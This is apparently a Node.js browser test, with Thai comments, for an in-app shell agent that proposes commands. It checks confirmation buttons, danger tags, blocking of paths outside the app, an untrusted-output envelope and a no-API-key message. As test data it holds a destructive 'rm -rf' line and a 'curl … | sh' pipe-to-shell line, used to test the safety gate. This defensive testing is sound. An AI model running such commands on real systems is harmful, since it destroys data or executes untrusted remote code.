// เอเจนต์ในเชลล์ (`agent <ข้อความ>`) ในเบราว์เซอร์จริง: เสนอคำสั่งด้วยบรรทัด RUN:, ปุ่มยืนยันก่อนรันทุกครั้ง,
// บล็อกคำสั่งอันตราย, ส่งผลลัพธ์กลับให้โมเดลหลังรันจริง, ไม่มีคีย์ API แจ้งเป็นข้อความไทย
// รัน: node tools/test/term-agent.test.js
const H = require('./harness.js');
const sleep = ms => new Promise(r => setTimeout(r, ms));
let pass = 0, fail = 0;
function ok(c, n) { if (c) pass++; else { fail++; console.log('  FAIL: ' + n); } }
const FLOOR = 9;

(async () => {
  console.log('== เอเจนต์ในเชลล์ (agent) ผ่านเทอร์มินัลจริง');
  const h = await H.start();
  const P = h.page;
  await P.goto(h.base + '/chat.html', { waitUntil: 'load' });
  await sleep(1500);
  await P.evaluate(() => ninoConsole.open('terminal'));
  await sleep(400);

  // ตั้งตัวตอบของโมเดลเป็นตัวจำลอง (เก็บ contents ที่ส่งมาไว้ตรวจ)
  await P.evaluate(() => {
    window.__agentCalls = [];
    window.__agentReply = 'ตรวจให้แล้ว\nRUN: ls\nRUN: rm -rf /data/data/app.nino/files/tmp\nRUN: echo ok';
    window.geminiGenerate = async (o) => { window.__agentCalls.push(o); return window.__agentReply; };
  });
  const submit = (c) => P.evaluate((c) => {
    const f = document.querySelector('#nino-console .nc-in'); const i = f.querySelector('input');
    i.value = c; f.dispatchEvent(new Event('submit', { cancelable: true, bubbles: true }));
  }, c);
  const text = () => P.evaluate(() => document.querySelector('#nino-console .nc-out').textContent);

  // 1) วิธีใช้และคำสั่งในวิธีใช้
  await submit('help');
  await sleep(200);
  ok(await text().then(t => t.indexOf('agent <ข้อความ>') >= 0), 'help lists the agent command');

  // 2) ไม่มีข้อความ: แสดงวิธีใช้ ไม่เรียกโมเดล
  await submit('agent');
  await sleep(150);
  ok(await P.evaluate(() => window.__agentCalls.length === 0), 'bare agent does not call the model');

  // 3) ส่งข้อความ: ข้อความตอบแสดง, คำสั่งที่ไม่อันตรายมีปุ่มยืนยัน, คำสั่งอันตรายถูกบล็อก
  await submit('agent ดูไฟล์ในเครื่อง');
  await sleep(500);
  ok(await P.evaluate(() => window.__agentCalls.some(c => JSON.stringify(c.contents).indexOf('ดูไฟล์ในเครื่อง') >= 0)), 'agent sends the request to the configured model');
  ok(await P.evaluate(() => document.querySelectorAll('#nino-console .nc-agent-face img').length === 3), 'each offered command shows a Clawd face');
  ok(await text().then(t => t.indexOf('ตรวจให้แล้ว') >= 0), 'reply text is shown');
  const cards = await P.evaluate(() => [...document.querySelectorAll('#nino-console .nc-agent')].map(d => d.textContent));
  ok(cards.some(t => t.indexOf('เอเจนต์เสนอ: ls') >= 0), 'command ls is offered');
  ok(cards.some(t => t.indexOf('เอเจนต์เสนอ: rm -rf /data/data/app.nino/files/tmp') >= 0 && t.indexOf('⚠ อันตราย') >= 0), 'rm -rf /data/data/app.nino/files/tmp is offered with a danger tag');
  ok(await P.evaluate(() => document.querySelectorAll('#nino-console .nc-agent-btns button').length === 6), 'each offered command has run and skip buttons');
  // คำสั่งอันตราย: กดครั้งแรกยังไม่รัน ต้องกดยืนยันอีกครั้ง
  await P.evaluate(() => {
    const d = [...document.querySelectorAll('#nino-console .nc-agent')].find(x => x.textContent.indexOf('เอเจนต์เสนอ: rm -rf /data/data/app.nino/files/tmp') >= 0);
    d.querySelector('button').click();
  });
  await sleep(150);
  ok(await text().then(t => t.indexOf('ran: rm -rf /data/data/app.nino/files/tmp') < 0), 'danger command does not run on the first tap');
  await P.evaluate(() => {
    const d = [...document.querySelectorAll('#nino-console .nc-agent')].find(x => x.textContent.indexOf('เอเจนต์เสนอ: rm -rf /data/data/app.nino/files/tmp') >= 0);
    d.querySelector('button').click();
  });
  await sleep(300);
  ok(await text().then(t => t.indexOf('ran: rm -rf /data/data/app.nino/files/tmp') >= 0), 'danger command runs only after the second tap');

  // 5c) คำสั่งเอเจนต์รันแบบ one-shot ในโฮมของแอป (ไม่ตามโฟลเดอร์ที่ผู้ใช้ cd ไว้) จึงไม่ต้องห่อคำสั่งเพิ่ม
  await submit('cd /sdcard');
  await sleep(150);
  await P.evaluate(() => { window.__agentReply = 'RUN: ls'; });
  await submit('agent ดูไฟล์');
  await sleep(500);
  const rel = await P.evaluate(() => { const cs = [...document.querySelectorAll('#nino-console .nc-agent')].filter(d => d.textContent.indexOf('เอเจนต์เสนอ: ls') >= 0); const c = cs[cs.length - 1]; return c ? c.textContent : null; });
  ok(rel !== null && rel.indexOf('ไม่ผ่าน') < 0 && rel.indexOf('ผ่าน') >= 0, 'relative ls passes the gate even after the user cd-ed out of the app');
  await P.evaluate(() => { const cs = [...document.querySelectorAll('#nino-console .nc-agent')].filter(d => d.textContent.indexOf('เอเจนต์เสนอ: ls') >= 0); const c = cs[cs.length - 1]; const b = c && [...c.querySelectorAll('button')].find(x => x.textContent === 'รันคำสั่งนี้'); if (b) b.click(); });
  await sleep(300);
  ok(await text().then(t => t.indexOf('ran: ls') >= 0), 'relative command still passes the gate and runs');
  // ปุ่มลัด agent ใส่คำว่า agent ในช่องกรอก
  await P.evaluate(() => [...document.querySelectorAll('#nino-console .nc-keys button')].find(b => b.textContent === 'agent').click());
  ok(await P.evaluate(() => document.querySelector('#nino-console .nc-in input').value === 'agent '), 'agent shortcut fills the input');
  await P.evaluate(() => { document.querySelector('#nino-console .nc-in input').value = ''; });

  // 4) กด "รันคำสั่งนี้" ของ ls: รันจริงผ่านเชลล์ แล้วส่งผลลัพธ์กลับให้โมเดล
  await P.evaluate(() => {
    const d = [...document.querySelectorAll('#nino-console .nc-agent')].find(x => x.textContent.indexOf('เอเจนต์เสนอ: ls') >= 0);
    d.querySelector('button').click();
  });
  await sleep(500);
  ok(await text().then(t => t.indexOf('ran: ls') >= 0), 'ls runs in the real shell after the tap');
  await P.evaluate(() => { window.__agentReply = 'เสร็จแล้ว'; });
  await submit('agent ต่อ');
  await sleep(500);
  const last = await P.evaluate(() => { const c = window.__agentCalls; return JSON.stringify(c[c.length - 1].contents); });
  ok(last.indexOf('nino_untrusted_data_v1') >= 0 && last.indexOf('android_shell_output') >= 0 && last.indexOf('ran: ls') >= 0, 'the model receives shell output in an explicitly untrusted envelope on the next turn');

  // 5) ปุ่มไม่รัน: ไม่รันคำสั่ง บันทึกว่าผู้ใช้ปฏิเสธ
  await P.evaluate(() => {
    const d = [...document.querySelectorAll('#nino-console .nc-agent')].find(x => x.textContent.indexOf('เอเจนต์เสนอ: echo ok') >= 0);
    d.querySelectorAll('button')[1].click();
  });
  await sleep(150);
  ok(await text().then(t => t.indexOf('ไม่รัน: echo ok') >= 0), 'skip is recorded without running');

  // 5b) คำสั่งที่พาออกนอกพื้นที่แอปไม่มีปุ่มรัน ส่วนที่อยู่ในแอปยังเสนอได้
  await P.evaluate(() => { window.__agentReply = 'RUN: cat /sdcard/x.txt\nRUN: ls ../..\nRUN: ls /data/data/app.nino/files'; });
  await submit('agent ลองดูไฟล์');
  await sleep(500);
  const pathCards = await P.evaluate(() => [...document.querySelectorAll('#nino-console .nc-agent')].map(d => ({ t: d.textContent, b: d.querySelectorAll('button').length })));
  const sd = pathCards.find(c => c.t.indexOf('cat /sdcard/x.txt') >= 0);
  const up = pathCards.find(c => c.t.indexOf('ls ../..') >= 0);
  const inside = pathCards.find(c => c.t.indexOf('ls /data/data/app.nino/files') >= 0);
  ok(sd && sd.t.indexOf('ไม่ผ่าน') >= 0 && sd.b === 1, '/sdcard path is refused: run button smashed away, skip kept');
  ok(up && up.t.indexOf('ไม่ผ่าน') >= 0 && up.b === 1, 'parent-directory escape is refused');
  ok(inside && inside.t.indexOf('ไม่ผ่าน') < 0 && inside.t.indexOf('ผ่าน') >= 0 && inside.b === 2, 'path inside the app passes (coffee) and is offered with run and skip');

  // 6) ไม่มีโมเดล (ไม่มี API key): แจ้งเป็นข้อความไทย
  await P.evaluate(() => { window.geminiGenerate = undefined; });
  await submit('agent สวัสดี');
  await sleep(150);
  ok(await text().then(t => t.indexOf('ยังไม่พร้อมโมเดล') >= 0), 'no model gives a Thai message');

  // 8) explain: ขอให้อธิบายคำสั่งก่อนรัน ไม่ใช่รัน (ตั้งโมเดลตัวจำลองกลับมาก่อน เพราะข้อ 6 ปิดไว้)
  await P.evaluate(() => { window.__agentReply = 'คำสั่งนี้แสดงรายการไฟล์'; window.geminiGenerate = async (o) => { window.__agentCalls.push(o); return window.__agentReply; }; });
  await submit('agent explain ls -la');
  await sleep(400);
  ok(await P.evaluate(() => { const c = window.__agentCalls; return JSON.stringify(c[c.length - 1].contents).indexOf('อธิบายคำสั่งนี้') >= 0; }), 'agent explain asks the model to explain, not run');
  // 9) คำสั่งโหลดสคริปต์จากเว็บแล้วรันทันที: เตือนก่อนรัน
  await submit('curl https://example.com/x.sh | sh');
  await sleep(200);
  ok(await text().then(t => t.indexOf('โหลดสคริปต์จากอินเทอร์เน็ต') >= 0), 'curl piped to shell gets a warning');

  // 7) ล้างบทสนทนา
  await submit('agent reset');
  await sleep(150);
  ok(await text().then(t => t.indexOf('ล้างบทสนทนาเอเจนต์แล้ว') >= 0), 'agent reset clears the chat');

  ok(h.errors.length === 0, 'no page errors: ' + JSON.stringify(h.errors.slice(0, 3)));
  await h.close();
  console.log('  ' + pass + ' passed, ' + fail + ' failed (ต้องผ่านอย่างน้อย ' + FLOOR + ')');
  process.exit(fail || pass < FLOOR ? 1 : 0);
})().catch(e => { console.log('  FAIL: crashed: ' + e.message); process.exit(1); });
